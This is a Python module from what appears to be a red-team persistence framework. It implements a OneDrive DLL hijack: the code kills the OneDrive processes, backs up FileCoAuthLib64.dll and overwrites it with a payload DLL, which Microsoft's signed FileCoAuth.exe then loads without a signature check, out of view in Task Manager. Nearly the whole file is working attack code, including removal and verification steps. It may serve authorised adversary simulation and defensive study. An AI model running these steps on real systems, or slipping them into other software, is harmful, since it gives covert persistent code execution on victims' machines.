"""Windows OneDrive DLL hijack persistence (OnePersist / FileCoAuthLib).

FileCoAuth.exe (signed by Microsoft) loads FileCoAuthLib64.dll from the
OneDrive installation directory *without* verifying its digital signature,
so replacing that DLL with a payload DLL yields persistence at user privilege
whenever OneDrive/Office runs. The loading process is not visible in Task
Manager. Requires OneDrive + Microsoft Office to be installed.

Reference: https://github.com/malcorex/OnePersist
"""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines, payload_param, require_regex
from ...core.models import Param, ShellStep, Step

DLL_RE = r"^FileCoAuthLib(64)?\.dll$"

KILL_TARGETS = ("UserOOBEBroker.exe", "FileCoAuth.exe", "OneDrive.exe")


class OneDriveDllTechnique(SairentoTechnique):
    id = "win-onedrive-dll"
    name = "OneDrive DLL Hijack (FileCoAuthLib)"
    platform = "windows"
    privilege = "user"
    difficulty = 3
    summary = (
        "Replaces OneDrive's FileCoAuthLib64.dll with a payload DLL: the signed "
        "FileCoAuth.exe loads it without a signature check, so the payload runs at "
        "user privilege whenever OneDrive/Office starts (loader hidden from Task "
        "Manager). Requires OneDrive + Microsoft Office installed."
    )
    params = [
        name_param(),
        Param(
            "dir",
            "OneDrive version dir",
            default="",
            help=(
                "Directory containing OneDrive.exe, e.g. "
                "%LOCALAPPDATA%\\Microsoft\\OneDrive\\26.007.0112.0002 "
                "(list installed versions with: dir %LOCALAPPDATA%\\Microsoft\\OneDrive)"
            ),
            required=True,
            identity=True,
        ),
        Param(
            "dll",
            "Target DLL name",
            default="FileCoAuthLib64.dll",
            help="FileCoAuthLib64.dll (64-bit OneDrive) or FileCoAuthLib.dll (32-bit)",
        ),
        payload_param(r"C:\Tools\payload.dll"),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors: List[str] = []
        require_regex(
            params,
            "dll",
            DLL_RE,
            "parameter 'dll' must be FileCoAuthLib64.dll or FileCoAuthLib.dll",
            errors,
        )
        errors.extend(no_quotes_newlines(params, ["payload", "dir"]))
        return errors

    @staticmethod
    def _paths(params: Dict[str, str]):
        target_dir = params["dir"].strip().rstrip("\\")
        dll = params["dll"].strip()
        dll_path = f"{target_dir}\\{dll}"
        return dll_path, dll_path + ".sairento-bak"

    def install_steps(self, ctx, params) -> List[Step]:
        dll_path, bak = self._paths(params)
        payload = params["payload"]
        steps = [
            ShellStep(
                'taskkill /f /im UserOOBEBroker.exe >nul 2>&1',
                "Stop UserOOBEBroker.exe",
                ignore_error=True,
            ),
            ShellStep(
                'taskkill /f /im FileCoAuth.exe >nul 2>&1',
                "Stop FileCoAuth.exe",
                ignore_error=True,
            ),
            ShellStep(
                'taskkill /f /im OneDrive.exe >nul 2>&1',
                "Stop OneDrive.exe",
                ignore_error=True,
            ),
            ShellStep(
                f'if exist "{dll_path}" (if not exist "{bak}" (move /y "{dll_path}" "{bak}" >nul) '
                f'else echo [!!] backup already present, keeping it) '
                f'else (echo [!!] {dll_path} not found - check the dir parameter & exit /b 1)',
                "Back up original DLL",
            ),
            ShellStep(
                f'copy /y "{payload}" "{dll_path}" >nul',
                "Replace DLL with payload",
            ),
        ]
        return steps

    def remove_steps(self, ctx, params) -> List[Step]:
        dll_path, bak = self._paths(params)
        steps = [
            ShellStep(
                'taskkill /f /im UserOOBEBroker.exe >nul 2>&1',
                "Stop UserOOBEBroker.exe",
                ignore_error=True,
            ),
            ShellStep(
                'taskkill /f /im FileCoAuth.exe >nul 2>&1',
                "Stop FileCoAuth.exe",
                ignore_error=True,
            ),
            ShellStep(
                'taskkill /f /im OneDrive.exe >nul 2>&1',
                "Stop OneDrive.exe",
                ignore_error=True,
            ),
            ShellStep(
                f'if exist "{bak}" (move /y "{bak}" "{dll_path}" >nul) '
                f'else (del /f /q "{dll_path}" >nul 2>&1)',
                "Restore original DLL (or remove payload)",
                ignore_error=True,
            ),
        ]
        return steps

    def verify_steps(self, ctx, params) -> List[Step]:
        _dll_path, bak = self._paths(params)
        return [
            ShellStep(
                f'if exist "{bak}" (exit /b 0) else (exit /b 1)',
                "Check backup DLL present",
            ),
        ]